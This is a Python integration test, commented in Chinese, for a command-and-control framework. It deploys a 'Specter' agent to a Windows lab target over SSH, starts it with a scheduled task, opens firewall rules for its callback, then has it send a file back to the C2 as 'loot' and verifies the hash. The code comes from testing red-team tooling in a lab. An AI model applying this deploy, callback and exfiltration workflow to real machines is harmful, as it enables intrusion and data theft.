"""场景 36：跨机 KCP 2515 下载落库（本机 C2 ↔ windows2 靶机）。

本机起 SmartLink（非 legacy listener，ECDH）→ Specter 上传到 windows2 并用
计划任务拉起 → 靶机回连本机 listener → CDP 下发屏幕流（2590，host 必须填
本机面朝靶机的地址）注册 UDP 数据面 → CDP 下发下载 → 512 KB 经 KCP 2515
回到本机 → ts_loot 落盘且 SHA-256 与源一致；ts_transfers 为 success；
2515 派发 ≥5 条、合计字节 ∈ [524288, 532480]，且无 KCP 异常串。

与场景 35 的差异：agent 在靶机上；屏幕载荷 host 不能写 127.0.0.1，否则
靶机把屏幕流发到自己回环。agent 无 stdout，存活只看 tasklist。
"""

from __future__ import annotations

import base64, hashlib, shutil, socket, subprocess, sys, time
from pathlib import Path

from lib import ScenarioSkipped
from lib.agent_checkin import (build_callback_url, build_specter_command,
    resolve_specter_exe, tail_text, wait_for_agent_row,
    wait_for_established)
from lib.app_boot import (SINGLE_INSTANCE_PORT, count_established,
    database_path_for, find_new_log_files, inject_logging_block,
    parse_profile_listener_port, port_in_use, seed_listener_row, start_app,
    stop_process, wait_for_database, wait_for_log_line,
    wait_for_port_or_exit, webview_debug_env)
from lib.deploy import (DeployError, ensure_work_dir, execute_background,
    firewall_allow_outbound_tcp, firewall_allow_program,
    firewall_remove_outbound_tcp, firewall_remove_program, run_remote, upload)
from lib.kcp_download import (assert_no_kcp_anomalies, count_kcp_2515,
    invoke_cdp_helper, new_agent_id_for_host, read_agent_ids_for_host,
    read_public_key_from_db,
    read_public_key_from_logs, read_transfer_row, wait_for_download_loot)
from lib.wait import ScenarioFailed

DESCRIPTION = "跨机（windows2）KCP 2515 下载落库"
WINDOWS_REQUIRED = True

#: 启动等待下限 / 日志宽限 / 落库下限（秒），以及下载、CDP、CDP 就绪预算（秒）。
_MIN_BOOT_TIMEOUT_SECS, _LOG_GRACE_SECS, _MIN_AGENT_ROW_TIMEOUT_SECS = 60.0, 30.0, 5.0
_LOOT_TIMEOUT_SECS, _CDP_TIMEOUT_SECS, _CDP_READY_TIMEOUT_SECS = 90.0, 120.0, 60.0
#: 远端单条 SSH 命令上限（秒）；tasklist / taskkill 够用。
_REMOTE_CMD_TIMEOUT_SECS = 60
#: WebView2 调试端口，必须与 extra_env 一致；源文件 512 KB，逐字节 i%251。
_CDP_PORT, _SOURCE_SIZE, _SOURCE_MOD = 9333, 524_288, 251
#: 2515 合计字节允许上浮 8 KB；最少派发条数（正常分片远多于此）。
_KCP_OVERHEAD_LIMIT, _MIN_KCP_DISPATCH = 8_192, 5
#: 2590 载荷：action=1(START) + 大端端口 2601(0x0A29) + host_len + host。
_SCREEN_ACTION_START, _SCREEN_PORT_HI, _SCREEN_PORT_LO = 1, 0x0A, 0x29

_TEMP_PROFILE_NAME, _LOG_DIR_NAME, _LOG_PREFIX = "profile.yaotl", "logs", "master-remote"
_BOOTSTRAP_LOG_PREFIX, _BOOT_READY_LINE = "remote-bootstrap", "SmartLink 单进程核心已启动"
_LISTENER_READY_LINE, _SCREEN_CHANNEL_LINE = "listener started", "screen udp channel established"
_KCP_SESSION_LINE, _SEEDED_LISTENER_NAME = "kcp lane session established", "default"
_SOURCE_NAME, _APP_STDOUT_NAME = "source_512k.bin", "app-stdout.log"
_BOOTSTRAP_STDOUT_NAME, _REMOTE_EXE_NAME = "bootstrap-stdout.log", "specter.exe"
_SPECTER_IMAGE, _KILL_TIMEOUT_SECS = "specter.exe", 15
_CDP_SCRIPT = Path(__file__).resolve().parent.parent / "lib" / "invoke_cdp.mjs"


def _detect_local_ip(remote_host: str) -> str | None:
    """探测面朝靶机的本机地址；UDP connect 只查路由表，不发包。"""
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as probe:
            probe.settimeout(2.0)
            probe.connect((remote_host, 22))
            return probe.getsockname()[0]
    except OSError:
        return None


def _screen_payload(host: str) -> str:
    """拼 2590 载荷：action + 大端端口 2601 + host 长度 + UTF-8 host。"""
    raw = host.encode("utf-8")
    body = bytes([_SCREEN_ACTION_START, _SCREEN_PORT_HI, _SCREEN_PORT_LO, len(raw)])
    return base64.b64encode(body + raw).decode("ascii")


def _remote_exe_path(work_dir: str) -> str:
    """远端 Specter 全路径；work_dir 可能带尾反斜杠，先削掉。"""
    return f"{work_dir.rstrip(chr(92))}\\{_REMOTE_EXE_NAME}"


def _remote_tasklist(target) -> str:
    """靶机 tasklist 输出；SSH 抖动时返回错误串，交给主超时给现场。"""
    try:
        return run_remote(
            target, f'tasklist /FI "IMAGENAME eq {_SPECTER_IMAGE}" /NH',
            timeout=_REMOTE_CMD_TIMEOUT_SECS,
        )
    except DeployError as exc:
        return f"<tasklist 失败: {exc}>"


def _kill_remote_specter(target) -> None:
    """best-effort 清残留；旧进程占着 exe 会让上传失败。"""
    try:
        run_remote(target, f"taskkill /F /IM {_SPECTER_IMAGE}", timeout=_KILL_TIMEOUT_SECS)
    except DeployError as exc:
        print(f"  [warn] 清理靶机残留 Specter 失败（忽略）: {exc}")


def _wait_transfer_success(db_path, agent_id: int, timeout: float = 10.0) -> dict | None:
    """等 ts_transfers 出现 success 终态；超时返回最后一次读到的行。"""
    deadline = time.monotonic() + timeout
    while True:
        row = read_transfer_row(db_path, agent_id)
        if row is not None and row.get("status") == "success":
            return row
        if time.monotonic() >= deadline:
            return row
        time.sleep(0.2)


def _remote_log_tail(target, limit: int = 30) -> str:
    """best-effort 取靶机 Specter 最近一份日志尾部；读不到只回一行占位。"""
    log_glob = f"{target.work_dir.rstrip(chr(92))}\\logs\\*.log"
    script = (f"Get-ChildItem -Path '{log_glob}' | Sort-Object LastWriteTime "
              f"| Select-Object -Last 1 | Get-Content -Tail {limit}")
    try:
        return run_remote(target, f'powershell -NoProfile -Command "{script}"',
                          timeout=_REMOTE_CMD_TIMEOUT_SECS).strip() or "<空>"
    except DeployError as exc:
        return f"<靶机日志读取失败: {exc}>"


def _describe_failure(exc, *, target, log_dir, since, app_proc) -> str:
    """把异常、本机日志尾部与靶机进程现场拼成一条失败信息。"""
    exits = app_proc.poll() if app_proc is not None else "未启动"
    lines = [str(exc), f"应用退出码: {exits}", f"靶机 {target.host} tasklist:",
             _remote_tasklist(target).strip() or "<空>",
             "--- 靶机 Specter 日志尾部 ---", _remote_log_tail(target)]
    app_logs = find_new_log_files(log_dir, _LOG_PREFIX, since)
    if app_logs and (tail := tail_text(app_logs[-1])):
        lines.extend([f"--- {app_logs[-1].name} 尾部 ---", tail])
    return "\n".join(lines)


def run(ctx) -> None:
    """本机起 C2，靶机跑 Specter，核对屏幕数据面与 KCP 下载落库。"""
    if sys.platform != "win32":
        raise ScenarioSkipped("本机必须是 Windows（SmartLink 与 CDP 都在本机）")
    if ctx.app is None:
        raise ScenarioSkipped("未解析到 SmartLink 可执行文件或 profile")
    if ctx.run_dir is None:
        raise ScenarioSkipped("运行目录未初始化")
    target = ctx.windows2
    if target is None:
        raise ScenarioSkipped("targets.toml 未配置 [windows2]，跨机用例没有靶机")
    if port_in_use(SINGLE_INSTANCE_PORT):
        raise ScenarioSkipped(f"端口 {SINGLE_INSTANCE_PORT} 已被占用")
    if "specter" not in ((ctx.env.get("agents") or {}).get("available") or []):
        raise ScenarioSkipped("env.toml 的 [agents].available 未登记 specter")
    repo_root = Path(__file__).resolve().parent.parent.parent
    specter_exe = resolve_specter_exe(repo_root)
    if specter_exe is None:
        raise ScenarioSkipped("未找到 Specter 可执行文件")
    node_exe = shutil.which("node")
    if node_exe is None:
        raise ScenarioSkipped("PATH 里没有 node，无法通过 CDP 下发命令")
    if not _CDP_SCRIPT.is_file():
        raise ScenarioFailed(f"CDP 辅助脚本不存在: {_CDP_SCRIPT}")
    local_ip = _detect_local_ip(target.host)
    if local_ip is None:
        raise ScenarioSkipped(f"无法探测面朝 {target.host} 的本机地址")

    run_dir = Path(ctx.run_dir)
    source_text = Path(ctx.app.profile_path).read_text(encoding="utf-8")
    listener_port = parse_profile_listener_port(source_text)
    log_dir = run_dir / _LOG_DIR_NAME
    log_dir.mkdir(parents=True, exist_ok=True)
    temp_profile = run_dir / _TEMP_PROFILE_NAME
    # JSON 日志是公钥主取路（fields.public_key）；只改临时副本。
    injected = inject_logging_block(source_text, str(log_dir), _LOG_PREFIX, log_format="Json")
    temp_profile.write_text(injected, encoding="utf-8", newline="\n")

    remote_exe = _remote_exe_path(target.work_dir)
    boot_timeout = max(float(ctx.timeouts.listener_startup), _MIN_BOOT_TIMEOUT_SECS)
    database_timeout = boot_timeout + _LOG_GRACE_SECS
    app_stdout, bootstrap_stdout = run_dir / _APP_STDOUT_NAME, run_dir / _BOOTSTRAP_STDOUT_NAME
    db_path = database_path_for(run_dir)
    app_proc, remote_started = None, False
    since = time.time()
    try:
        # ---- 靶机准备：清残留 → 上传 → 开防火墙 → 放行回连 ----
        _kill_remote_specter(target)
        ensure_work_dir(target)
        upload(target, specter_exe, remote_exe)
        firewall_allow_program(target, remote_exe)
        firewall_allow_outbound_tcp(target, local_ip, listener_port)

        # ---- 第一段：bootstrap 建库 ----
        bootstrap_since = time.time()
        with bootstrap_stdout.open("w", encoding="utf-8", newline="\n") as out:
            app_proc = start_app(
                ctx.app.exe_path, temp_profile, cwd=run_dir, stdout=out,
                extra_env={"SMARTLINK_LOG_DIR": str(log_dir),
                           "SMARTLINK_LOG_PREFIX": _BOOTSTRAP_LOG_PREFIX},
            )
            wait_for_log_line(log_dir, _BOOTSTRAP_LOG_PREFIX, _BOOT_READY_LINE,
                              since=bootstrap_since, timeout=database_timeout)
            wait_for_database(run_dir, timeout=database_timeout)
        stop_process(app_proc, ports=(listener_port, SINGLE_INSTANCE_PORT))
        app_proc = None

        # ---- 第二段：seed 非 legacy listener（callback_host 是本机地址）----
        seed_listener_row(
            db_path, name=_SEEDED_LISTENER_NAME, bind_port=listener_port,
            callback_host=local_ip, legacy_mode=False,
        )
        since = time.time()
        with app_stdout.open("w", encoding="utf-8", newline="\n") as out:
            app_proc = start_app(
                ctx.app.exe_path, temp_profile, cwd=run_dir, stdout=out,
                extra_env={**webview_debug_env(_CDP_PORT),
                           "SMARTLINK_LOG_DIR": str(log_dir),
                           "SMARTLINK_LOG_PREFIX": _LOG_PREFIX},
            )
            wait_for_port_or_exit(app_proc, "127.0.0.1", listener_port, timeout=boot_timeout)
        wait_for_log_line(log_dir, _LOG_PREFIX, _LISTENER_READY_LINE,
                          since=since, timeout=boot_timeout + _LOG_GRACE_SECS)
        wait_for_port_or_exit(app_proc, "127.0.0.1", _CDP_PORT, timeout=_CDP_READY_TIMEOUT_SECS)

        public_key = read_public_key_from_logs(
            log_dir, _LOG_PREFIX, since, timeout=10.0
        ) or read_public_key_from_db(db_path, _SEEDED_LISTENER_NAME)
        if not public_key:
            raise ScenarioFailed("日志与 ts_listener_keypairs 都没有取到 listener 公钥")

        # 拉起前快照：同主机的历史 agent（上一次 run 的同靶机行）全部排除。
        known_agent_ids = set(read_agent_ids_for_host(db_path, target.host))
        command = build_specter_command(
            remote_exe, build_callback_url(local_ip, listener_port),
            listener_pub_key=public_key,
        )
        # Windows 计划任务只能收 exe 路径，参数单独走 -Argument。
        remote_pid = execute_background(
            target, command[0], arguments=subprocess.list2cmdline(command[1:]),
        )
        remote_started = True
        print(f"  靶机 {target.host} Specter 已拉起，pid={remote_pid}")

        def _guard() -> None:
            """采样前先看靶机进程是否还在，避免空等满预算。"""
            if _SPECTER_IMAGE not in _remote_tasklist(target).lower():
                raise ScenarioFailed("靶机 Specter 提前退出（tasklist 里没有 specter.exe）")

        checkin_budget = float(ctx.timeouts.agent_checkin)
        deadline = time.monotonic() + checkin_budget
        established = wait_for_established(
            listener_port, timeout=checkin_budget,
            counter=lambda port: (_guard(), count_established(port))[1],
        )
        # 数据库跨场景复用：只认本场景在靶机 IP 上新增的那一行，不做“最大 ID”。
        agent_rows = wait_for_agent_row(
            db_path,
            timeout=max(deadline - time.monotonic(), _MIN_AGENT_ROW_TIMEOUT_SECS),
            counter=lambda path: (
                _guard(),
                len(set(read_agent_ids_for_host(path, target.host)) - known_agent_ids),
            )[1],
        )
        agent_id = new_agent_id_for_host(db_path, target.host, known_agent_ids)
        # Rust 只按十六进制解析 agent_id；必须是 8 位大写 hex
        # （common/src/domain/agents.rs:224），十进制会被当 hex 读错。
        demon_id = f"{agent_id:08X}"

        source_path = run_dir / _SOURCE_NAME
        source_path.write_bytes(bytes(i % _SOURCE_MOD for i in range(_SOURCE_SIZE)))
        source_sha = hashlib.sha256(source_path.read_bytes()).hexdigest()
        # 靶机 agent 打开的是靶机本地路径；本机 run_dir 在靶机上不存在，
        # 必须先 SCP 上传，否则 FsDownload 直接 os error 3（remote-specter.log 佐证）。
        remote_source = f"{target.work_dir.rstrip(chr(92))}\\{_SOURCE_NAME}"
        upload(target, source_path, remote_source)
        screen_payload = _screen_payload(local_ip)

        # 第一次 CDP：下发屏幕流，注册 KCP 2515 依赖的 UDP 数据面。
        screen_since = time.time()
        invoke_cdp_helper(
            node_exe, _CDP_SCRIPT, agent_id=demon_id, remote_path=remote_source,
            payload_b64=screen_payload, cdp_port=_CDP_PORT, mode="start",
            timeout=_CDP_TIMEOUT_SECS,
        )
        wait_for_log_line(log_dir, _LOG_PREFIX, _SCREEN_CHANNEL_LINE,
                          since=screen_since, timeout=_LOOT_TIMEOUT_SECS)

        # 第二次 CDP：下发下载；两次间隔必须小于 60 秒命令窗口。
        download_since = time.time()
        invoke_cdp_helper(
            node_exe, _CDP_SCRIPT, agent_id=demon_id, remote_path=remote_source,
            payload_b64=screen_payload, cdp_port=_CDP_PORT, mode="download",
            timeout=_CDP_TIMEOUT_SECS,
        )
        # KCP 会话由首条 2515 数据报触发（screen_udp.rs:625），只能在下载后等。
        wait_for_log_line(log_dir, _LOG_PREFIX, _KCP_SESSION_LINE,
                          since=download_since, timeout=_LOOT_TIMEOUT_SECS)
        loot = wait_for_download_loot(db_path, agent_id, timeout=_LOOT_TIMEOUT_SECS)
        loot_path = Path(str(loot["storage_path"]))
        if not loot_path.is_absolute():
            loot_path = run_dir / loot_path
        if not loot_path.is_file():
            raise ScenarioFailed(f"ts_loot 指向的文件不存在: {loot_path}")
        loot_sha = hashlib.sha256(loot_path.read_bytes()).hexdigest()
        if loot_sha != source_sha:
            raise ScenarioFailed(f"落盘哈希不一致：源 {source_sha}，落盘 {loot_sha}")
        if int(loot["size_bytes"]) != _SOURCE_SIZE:
            raise ScenarioFailed(f"ts_loot.size_bytes={loot['size_bytes']}，期望 {_SOURCE_SIZE}")

        transfer = _wait_transfer_success(db_path, agent_id)
        if transfer is None or transfer.get("status") != "success":
            raise ScenarioFailed(f"ts_transfers 未成功: {transfer!r}")
        if int(transfer.get("transferred_bytes") or 0) != _SOURCE_SIZE:
            raise ScenarioFailed(f"transferred_bytes={transfer.get('transferred_bytes')}")
        if transfer.get("error") is not None:
            raise ScenarioFailed(f"ts_transfers.error 非空: {transfer.get('error')!r}")
        if not str(transfer.get("task_id") or "").strip():
            raise ScenarioFailed("ts_transfers.task_id 为空")

        log_lines = [line for path in find_new_log_files(log_dir, _LOG_PREFIX, since)
                     for line in path.read_text(encoding="utf-8", errors="replace").splitlines()]
        assert_no_kcp_anomalies(log_lines)
        dispatch_count, total_bytes = count_kcp_2515(log_lines)
        if dispatch_count < _MIN_KCP_DISPATCH:
            raise ScenarioFailed(f"2515 派发 {dispatch_count} 条 < {_MIN_KCP_DISPATCH}，可能没走 KCP")
        if not (_SOURCE_SIZE <= total_bytes <= _SOURCE_SIZE + _KCP_OVERHEAD_LIMIT):
            raise ScenarioFailed(
                f"2515 合计字节 {total_bytes} 不在 "
                f"[{_SOURCE_SIZE}, {_SOURCE_SIZE + _KCP_OVERHEAD_LIMIT}] 内"
            )

        print(f"  本机 {local_ip} listener {listener_port} ESTABLISHED={established}，"
              f"ts_agents={agent_rows}，agent_id={demon_id}，"
              f"2515 派发 {dispatch_count} 条 / {total_bytes} 字节，"
              f"源 SHA-256={source_sha}，落盘={loot_path}")
    except Exception as exc:
        raise ScenarioFailed(
            _describe_failure(exc, target=target, log_dir=log_dir, since=since, app_proc=app_proc)
        ) from exc
    finally:
        if app_proc is not None:
            stop_process(app_proc, ports=(listener_port, SINGLE_INSTANCE_PORT))
        if remote_started:
            _kill_remote_specter(target)
        for cleanup in (lambda: firewall_remove_program(target, remote_exe),
                        lambda: firewall_remove_outbound_tcp(target, local_ip, listener_port)):
            try:
                cleanup()
            except DeployError as exc:
                print(f"  [warn] 清理靶机防火墙规则失败（忽略）: {exc}")